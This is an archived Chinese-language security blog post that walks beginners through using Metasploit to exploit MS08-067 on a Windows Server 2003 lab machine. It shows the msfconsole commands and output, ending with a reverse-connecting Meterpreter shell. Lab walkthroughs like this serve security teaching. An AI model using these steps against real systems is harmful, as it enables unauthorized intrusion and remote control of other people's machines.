---
title: 初识Metasploit
author: Kingkk
blog_name: Kingkk's Blog
blog_url: https://www.kingkk.com/
source_url: https://www.kingkk.com/2018/03/%E5%88%9D%E8%AF%86metasploit
published_at: '2018-03-21'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: 攻击计算机，导致其产生漏洞的代码 攻陷计算机之后的利用代码，帮助我们控制对方机器 攻击机： Linux kali 4.6.0 192.168.112.128 被攻击机： windows server 2003 192.168.112.131
  进入metasploit命令行 msfconsole 搜索对应的exploit...
license: 版权归原作者所有
content_hash: sha256:828b9bb329ac951e33600cfbffae1fe41cc5f40b7114823ef98df385174fdd1b
---

> **原文标题**：初识Metasploit
> **作者 / 博客**：Kingkk（[Kingkk's Blog](https://www.kingkk.com/)）
> **原文链接**：<https://www.kingkk.com/2018/03/%E5%88%9D%E8%AF%86metasploit>
> **发布日期**：2018-03-21 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### 术语简介

###### 漏洞攻击（exploit）：

攻击计算机，导致其产生漏洞的代码

###### 攻击载荷（payload）：

攻陷计算机之后的利用代码，帮助我们控制对方机器

### 攻击流程

**攻击机**： Linux kali 4.6.0 192.168.112.128 **被攻击机**： windows server 2003 192.168.112.131 进入metasploit命令行

msfconsole

搜索对应的exploit

msf > **search ms08_067**
[!] Module database cache not built yet, using slow search

# Matching Modules

Name Disclosure Date Rank Description
 ---- --------------- ---- ———–
 exploit/windows/smb/ms08_067_netapi 2008-10-28 great MS08-067 Microsoft Server Service Relative Path Stack Corruption

选择对应的exploit

msf > **use exploit/windows/smb/ms08_067_netapi**

查看对应exploit需要设置的参数

msf exploit(ms08_067_netapi) > **show options**

Module options (exploit/windows/smb/ms08_067_netapi):

Name Current Setting Required Description
---- --------------- -------- -----------
**RHOST** yes The target address
**RPORT** 445 yes The SMB service port
**SMBPIPE** BROWSER yes The pip name to use (BROWSER, SRVSVC)

Exploit target:

Id Name
 -- —-
 0 Automatic Targeting

需要设置对方ip RHOST

msf exploit(ms08_067_netapi) > **set RHOST 192.168.112.131**
RHOST => 192.168.112.131

然后，exploit

msf exploit(ms08_067_netapi) > **exploit**

[*] Started reverse TCP handler on 192.168.112.128:4444
[*] 192.168.112.131:445 - Automatically detecting the target…
[*] 192.168.112.131:445 - Fingerprint: Windows 2003 - - lang:Unknown
[*] 192.168.112.131:445 - Selected Target: Windows 2003 SP0 Universal
[*] 192.168.112.131:445 - Attempting to trigger the vulnerability…
[*] Sending stage (957999 bytes) to 192.168.112.131
[*] Meterpreter session 1 opened (192.168.112.128:4444 -> 192.168.112.131:1038) at 2018-03-21 21:04:03 +0800

meterpreter >

成功攻陷对方权限，获得一个meterpreter shell 一次简单的远程主机攻击就完成了

---

- [← Previous Post](/2018/03/rpo攻击/ "RPO攻击")
- [Next Post →](/2018/03/nmap简记/ "nmap简记")

##### [FEATURED TAGS](/tags/)

---

##### FRIENDS

- [mt](//98587329.github.io)
- [FAtwAER](//www.cflowerth.com)
- [lufei](//lufe1.cn)
- [gd](//0x3f97.github.io)
- [4dmin$5](http://www.lsafe.org)
- [theKingOfNight](http://www.thekingofnight.com/)
- [Hpdoger](http://www.thekingofnight.com/)
- [七月火](//mochazz.github.io/)
- [蒙尘](https://mengsec.com/)
- [Patrilic](https://patrilic.top/)
- [threedr3am](https://threedr3am.github.io/)
- [Ruilin](http://rui0.cn/)
- [zgao](https://zgao.top/)
- [zfjsec](https://www.zfjsec.com/)
